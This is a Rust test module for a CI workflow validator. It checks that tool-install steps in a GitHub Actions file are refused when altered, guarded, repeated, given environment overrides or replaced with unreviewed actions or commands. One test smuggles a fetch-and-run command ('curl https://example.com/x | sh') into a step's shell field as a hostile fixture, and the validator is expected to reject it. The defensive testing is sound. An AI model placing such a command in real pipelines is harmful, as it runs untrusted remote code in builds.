//! This module owns the install-step shape, multiplicity and run-command laws.

use super::super::super::tool_install::admit;
use super::super::super::{CI_PATH, DocumentationError};
use super::{
    POLICY_INSTALL_STEP, QUALITY_INSTALL_STEP, STRACE_STEP_NAME, assert_job_refusal, mutate_policy,
    mutate_quality,
};

#[test]
fn guarded_tool_install_step_is_refused() {
    let workflow = mutate_policy(
        "        uses: taiki-e/install-action@",
        "        if: false\n        uses: taiki-e/install-action@",
    );

    assert_job_refusal(
        &admit(&workflow),
        "jobs.dependency-policy",
        "tool install step fields are reviewed",
    );
}

#[test]
fn tool_install_step_environment_is_refused() {
    let workflow = mutate_policy(
        "        uses: taiki-e/install-action@",
        "        env:\n          CARGO_HOME: /tmp/elsewhere\n        uses: taiki-e/install-action@",
    );

    assert_job_refusal(
        &admit(&workflow),
        "jobs.dependency-policy",
        "tool install step fields are reviewed",
    );
}

#[test]
fn missing_tool_install_step_is_refused() {
    let workflow = mutate_quality(QUALITY_INSTALL_STEP, "");

    assert_job_refusal(
        &admit(&workflow),
        "jobs.quality",
        "pinned b3sum install step runs exactly once",
    );
}

#[test]
fn repeated_tool_install_step_is_refused() {
    let workflow = mutate_quality(QUALITY_INSTALL_STEP, &QUALITY_INSTALL_STEP.repeat(2));

    assert_job_refusal(
        &admit(&workflow),
        "jobs.quality",
        "pinned b3sum install step runs exactly once",
    );
}

#[test]
fn unreviewed_action_in_a_tool_install_job_is_refused() {
    let workflow = mutate_policy(
        "      - name: Check dependency policy\n",
        concat!(
            "      - name: Unreviewed action\n",
            "        uses: example/unreviewed-action@0123456789abcdef0123456789abcdef01234567\n",
            "      - name: Check dependency policy\n",
        ),
    );

    assert_job_refusal(
        &admit(&workflow),
        "jobs.dependency-policy",
        "job actions are reviewed",
    );
}

#[test]
fn changed_package_install_command_is_refused() {
    let workflow = mutate_quality(
        "sudo apt-get install --yes strace\n",
        "sudo apt-get install --yes strace ltrace\n",
    );

    assert_job_refusal(
        &admit(&workflow),
        "jobs.quality",
        "run commands that install tools are reviewed",
    );
}

#[test]
fn filesystem_campaigns_job_refuses_a_changed_package_install() {
    let workflow = mutate_policy(
        "sudo apt-get install --yes btrfs-progs\n",
        "sudo apt-get install --yes btrfs-progs xfsprogs\n",
    );

    assert_job_refusal(
        &admit(&workflow),
        "jobs.filesystem-campaigns",
        "run commands that install tools are reviewed",
    );
}

#[test]
fn unreviewed_cargo_install_command_is_refused() {
    let workflow = mutate_policy(
        "        run: cargo deny --workspace check\n",
        "        run: cargo install cargo-deny && cargo deny --workspace check\n",
    );

    assert_job_refusal(
        &admit(&workflow),
        "jobs.dependency-policy",
        "run commands that install tools are reviewed",
    );
}

#[test]
fn dependency_policy_job_refuses_a_missing_tool_install_step() {
    let workflow = mutate_policy(POLICY_INSTALL_STEP, "");

    assert_job_refusal(
        &admit(&workflow),
        "jobs.dependency-policy",
        "tool install action runs exactly once",
    );
}

#[test]
fn dependency_policy_job_refuses_a_repeated_tool_install_step() {
    let workflow = mutate_policy(POLICY_INSTALL_STEP, &POLICY_INSTALL_STEP.repeat(2));

    assert_job_refusal(
        &admit(&workflow),
        "jobs.dependency-policy",
        "tool install action runs exactly once",
    );
}

#[test]
fn reviewed_install_command_refuses_a_custom_shell() {
    let workflow = mutate_quality(
        STRACE_STEP_NAME,
        "      - name: Install Linux syscall observation tool\n        shell: curl https://example.com/x | sh; bash {0}\n",
    );

    assert_field_refusal(&admit(&workflow), "jobs.quality.steps.shell");
}

#[test]
fn reviewed_install_command_refuses_a_guard() {
    let workflow = mutate_quality(
        STRACE_STEP_NAME,
        "      - name: Install Linux syscall observation tool\n        if: false\n",
    );

    assert_field_refusal(&admit(&workflow), "jobs.quality.steps.if");
}

#[test]
fn reviewed_install_command_refuses_step_environment() {
    let workflow = mutate_quality(
        STRACE_STEP_NAME,
        "      - name: Install Linux syscall observation tool\n        env:\n          PATH: /tmp/elsewhere\n",
    );

    assert_field_refusal(&admit(&workflow), "jobs.quality.steps.env");
}

/// Asserts the refusal of one unreviewed field on the reviewed install command.
fn assert_field_refusal(result: &Result<(), DocumentationError>, field: &str) {
    assert!(
        matches!(
            result,
            Err(DocumentationError::RepositoryContractAt {
                path: CI_PATH,
                subject,
                requirement: "installing run step fields are exactly name and run",
            }) if subject == field
        ),
        "expected the step-field refusal at `{field}`; observed {result:?}"
    );
}
